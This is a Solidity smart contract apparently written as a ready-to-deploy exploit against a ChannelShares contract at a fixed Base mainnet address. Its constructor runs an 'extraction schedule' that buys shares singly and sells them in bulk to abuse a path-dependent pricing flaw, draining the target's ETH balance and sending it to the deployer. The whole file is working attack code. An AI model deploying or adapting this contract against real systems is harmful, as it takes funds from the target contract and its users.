// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IOldChannelShares {
    function getBuyPriceAfterFee(uint256 channelId, uint256 amount) external view returns (uint256);
    function buyShares(uint256 channelId, uint256 amount) external payable;
    function sellShares(uint256 channelId, uint256 amount) external payable;
}

/// @notice EX-69 atomic single-transaction executor for the earlier Chainchat
/// ChannelShares deployment 0x7b4bc828F63E7CA723c1365aF824d002049E5e74 on Base.
/// Constructor buys shares one at a time and sells them in one call across the
/// path-dependent power-of-two boundaries, then returns all proceeds to the
/// deploying EOA. No secrets, no privileged role, no external calls besides OLD.
contract ChainchatAtom {
    address constant OLD = 0x7b4bc828F63E7CA723c1365aF824d002049E5e74;
    address payable public immutable beneficiary;

    /// @notice msg.value must be at least 0.003529166666666665 ETH
    /// (the exact first-cycle cost of buying 4 shares singly at supply 1).
    constructor() payable {
        beneficiary = payable(msg.sender);
        // Optimal extraction schedule against the pinned 0.006142083333333333 ETH balance:
        // cycle sizes 4, 3, 2, 2. Each cycle buys every share singly (crossing the
        // path-dependent bit_length boundaries), then sells all shares in one call.
        _cycle(1, 4);
        _cycle(1, 3);
        _cycle(1, 2);
        _cycle(1, 2);
        (bool ok,) = beneficiary.call{value: address(this).balance}("");
        require(ok, "ChainchatAtom: sweep failed");
    }

    receive() external payable {}

    function _cycle(uint256 channelId, uint256 amount) internal {
        for (uint256 i = 0; i < amount; ++i) {
            uint256 cost = IOldChannelShares(OLD).getBuyPriceAfterFee(channelId, 1);
            IOldChannelShares(OLD).buyShares{value: cost}(channelId, 1);
        }
        IOldChannelShares(OLD).sellShares(channelId, amount);
    }
}
